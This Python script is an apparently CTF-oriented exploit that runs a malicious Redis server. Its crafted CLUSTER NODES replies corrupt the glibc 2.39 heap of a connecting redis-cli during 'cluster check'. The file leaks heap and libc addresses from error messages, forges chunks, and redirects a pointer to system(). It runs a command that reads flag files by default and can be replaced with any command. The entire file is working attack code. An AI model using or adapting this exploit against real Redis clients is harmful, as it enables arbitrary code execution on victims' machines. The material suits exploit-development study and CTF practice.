#!/usr/bin/env python3
"""Remote/local exploit variant for Ubuntu glibc 2.39."""
import os,pty,re,socket,struct,subprocess,sys,threading,time
from solve import recv_command,bulk

LOCAL_HOST='127.0.0.1'; LOCAL_PORT=6380
# Ubuntu glibc 2.39 main_arena+0x60, stored in F4's unsorted remainder.
MAIN_ARENA_REMAINDER=0x203b20
SYSTEM=0x58750

def p64(x):return struct.pack('<Q',x)

class RemoteExploitServer:
 def __init__(self, advertise_ip='127.0.0.1', advertise_port=6380):
  self.ip=advertise_ip;self.port=advertise_port
  self.lock=threading.Lock();self.nodes_count=0
  self.heap_base=None;self.libc_leak=None;self.libc_base=None
  self.heap_ready=threading.Event();self.libc_ready=threading.Event();self.stop=threading.Event()
  # F3 supplies the glibc-2.39 heap leak. F4/F6 are forged-chunk donors;
  # F5/F7 connect back for the libc-leak and system stages respectively.
  # Except for the corrupted leaker, every friend uses the callback endpoint.
  # The server returns invalid NODES replies for donors. This makes rejection
  # immediate even when the public tunnel host silently drops unrelated ports.
  # Use port -1 for the corrupted-IP heap leaker.  hiredis formats it as the
  # unsupported service name "-1", so getaddrinfo fails before attempting a
  # DNS lookup.  A normal positive port could make an unlucky pointer-shaped
  # hostname block in the remote resolver for over a minute.
  self.roles=[('B',advertise_port),('S1',advertise_port),('S2',advertise_port),('L',-1),
              ('D0',advertise_port),('E0',advertise_port),('D1',0),
              ('E1',advertise_port),('Z3',0)]
  ids={r:chr(98+i)*40 for i,(r,_) in enumerate(self.roles)}
  out=bytearray()
  for role,port in self.roles:
   # Public IPv4/callback port makes addr five bytes longer than the local
   # baseline. Using x instead of master keeps every callback line identical
   # in length; flag padding also normalizes the negative leaker port.
   addrlen=len(advertise_ip)+1+len(str(port))+1+len(str(port+10000))
   flaglen=26-addrlen       # match len("127.0.0.1:6380@16380 master")
   flags='master' if flaglen==6 else 'x'*flaglen
   out+=(f'{ids[role]} {advertise_ip}:{port}@{port+10000} '
         f'{flags} - 0 0 1 connected 0\n').encode()
  slots='71596 71636 105013 138613'
  rootflags='myself,master' if (len(advertise_ip)==9 and advertise_port==6380) else 'myself,x'
  root_tail=(f' {advertise_ip}:{advertise_port}@{advertise_port+10000} '
             f'{rootflags} - 0 0 1 connected {slots}\n').encode()
  # Normalize the entire root response rather than assuming a particular
  # public IPv4 text length.  The root ID remains in the same malloc class for
  # the expected callback addresses, so the measured friend layout is intact.
  rootid_len=907-len(out)-len(root_tail)
  if not 17 <= rootid_len <= 40:
   raise ValueError(f'callback address cannot preserve root layout (id={rootid_len})')
  out+=b'a'*rootid_len+root_tail
  self.root_reply=bytes(out)
  if len(self.root_reply)!=907:
   raise ValueError(f'root reply layout changed: {len(self.root_reply)} bytes')

 def leak_payload(self):
  if not self.heap_ready.wait(10):raise RuntimeError('heap leak timeout')
  root=self.heap_base
  data=bytearray(0x130);data[:2]=b'x\n';e0=0xa0
  data[e0-8:e0]=p64(0x40a1)
  data[e0:e0+8]=p64(0);data[e0+8:e0+16]=p64(0)
  # Use the bk link of the later unsorted chunk.  This is stable across the
  # reply allocations; as with any raw %s pointer disclosure, an ASLR-selected
  # embedded NUL can still truncate the leak and requires a fresh process.
  data[e0+0x10:e0+0x18]=p64(root+0x14e38)
  data[e0+0x18:e0+0x1c]=struct.pack('<I',9002)
  data[e0+0x38:e0+0x3c]=struct.pack('<I',1)
  return bytes(data)

 def shell_payload(self):
  if not self.heap_ready.wait(10):raise RuntimeError('heap leak timeout')
  if self.libc_base is None and not self.libc_ready.wait(10):raise RuntimeError('libc leak timeout')
  root=self.heap_base;base=root+0x21dd0;fake=base+0x20
  cmd=os.environ.get('CMD','cat /flag* /challenge/flag* /home/ctf/flag* 2>/dev/null').encode()+b'\0'
  if len(cmd)>0x68:raise ValueError('CMD too long')
  data=bytearray(0x130);data[:2]=b'x\n';data[0x30:0x30+len(cmd)]=cmd
  # F7 node begins 0xa0 bytes into the forged F6 flags-list allocation.
  data[0xa0:0xa8]=p64(fake)
  data[0x20+0xf0:0x20+0xf8]=p64(base+0x30)
  data[0x20+0xf8:0x20+0x100]=p64(self.libc_base+SYSTEM)
  return bytes(data)

 def handle(self,c):
  b=b''
  try:
   while not self.stop.is_set():
    a,b=recv_command(c,b)
    if a is None:return
    u=[x.upper() for x in a]
    if u[0]==b'INFO':c.sendall(bulk(b'redis_version:8.10.0\r\ncluster_enabled:1\r\n'))
    elif u[:2]==[b'CLUSTER',b'NODES']:
     with self.lock:self.nodes_count+=1;n=self.nodes_count
     print(f'[*] CLUSTER NODES stage {n}',file=sys.stderr,flush=True)
     if n==1:x=self.root_reply
     # Force one early clusterManagerLogErr call while the heap is still
     # consistent. This allocates stdout's 4K FILE buffer before either forged
     # chunk is freed; otherwise glibc 2.39's malloc_consolidate notices the
     # physically inconsistent fake 0x140 chunk during the libc disclosure.
     elif n==2:x=b'x\n'
     elif n in (3,4):
      flags='myself,master' if (len(self.ip)==9 and self.port==6380) else 'myself,x'
      x=(b'f'*40+f' {self.ip}:{self.port}@{self.port+10000} {flags} - 0 0 1 connected 0\n'.encode())
     # D0 performs one large allocation before its forged flags-list chunk is
     # released.  This drains fastbins left by the deterministic leaker path,
     # preventing the next connection from consolidating across fake chunks.
     elif n==5:x=b'x\n'+b'P'*0x1200
     elif n==6:x=self.leak_payload()
     elif n==7:x=self.shell_payload()
     else:x=(b'f'*40+f' {self.ip}:{self.port}@{self.port+10000} myself,x - 0 0 1 connected\n'.encode())
     c.sendall(bulk(x))
    elif u[0]==b'DBSIZE':c.sendall(b':0\r\n')
    elif u[:2]==[b'CLUSTER',b'INFO']:c.sendall(bulk(b'cluster_state:ok\r\n'))
    else:c.sendall(b'+OK\r\n')
  except Exception as e:print(f'[!] handler: {e!r}',file=sys.stderr,flush=True)
  finally:c.close()

 def serve(self,listener):
  listener.settimeout(.2)
  while not self.stop.is_set():
   try:c,_=listener.accept()
   except socket.timeout:continue
   except OSError:
    if self.stop.is_set():break
    raise
   threading.Thread(target=self.handle,args=(c,),daemon=True).start()

 def feed(self,data):
  # Feed accumulated instance stdout/stderr disclosures.
  if not hasattr(self,'output'):self.output=bytearray()
  self.output+=data;o=self.output
  hp=b'Could not connect to Redis at '
  if self.heap_base is None:
   # There are earlier ordinary failures. Scan all occurrences for the unique
   # five-byte binary disclosure terminated by F3's :-1.
   pos=0
   while 1:
    p=o.find(hp,pos)
    if p<0:break
    p+=len(hp);q=o.find(b':-1:',p)
    if q>=0 and q-p==5:
     disclosed=int.from_bytes(b'\x50'+o[p:q], 'little')
     self.heap_base=disclosed-0xd650
     print(f'\n[+] heap root node = {self.heap_base:#x}',flush=True);self.heap_ready.set();break
    pos=p
  lp=b'[ERR] Unable to load info for node '
  if self.libc_leak is None:
   pos=0
   while 1:
    p=o.find(lp,pos)
    if p<0:break
    p+=len(lp);q=o.find(b':9002',p)
    if q>=0 and 5<=q-p<=6:
     self.libc_leak=int.from_bytes(o[p:q].ljust(8,b'\0'),'little')
     self.libc_base=self.libc_leak-MAIN_ARENA_REMAINDER
     print(f'\n[+] unsorted leak = {self.libc_leak:#x}\n[+] libc base = {self.libc_base:#x}',flush=True)
     self.libc_ready.set();break
    pos=p

def listener_for(srv):
 l=socket.socket();l.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);l.bind((LOCAL_HOST,LOCAL_PORT));l.listen()
 threading.Thread(target=srv.serve,args=(l,),daemon=True).start();return l

def local():
 srv=RemoteExploitServer();l=listener_for(srv)
 bin=os.environ.get('BIN',os.path.join(os.path.dirname(__file__),'analysis/redis-cli239.bin'))
 master,slave=pty.openpty();env=dict(os.environ);env['TERM']='dumb'
 p=subprocess.Popen([bin,'--cluster','check','127.0.0.1:6380'],stdout=slave,stderr=slave,env=env);os.close(slave)
 try:
  while 1:
   try:d=os.read(master,4096)
   except OSError:break
   if not d:break
   sys.stdout.buffer.write(d);sys.stdout.buffer.flush();srv.feed(d)
 finally:p.wait();srv.stop.set();l.close();os.close(master)
 print(f'\n[*] exit={p.returncode}')
 return 0 if srv.libc_base else 1

if __name__=='__main__':raise SystemExit(local())
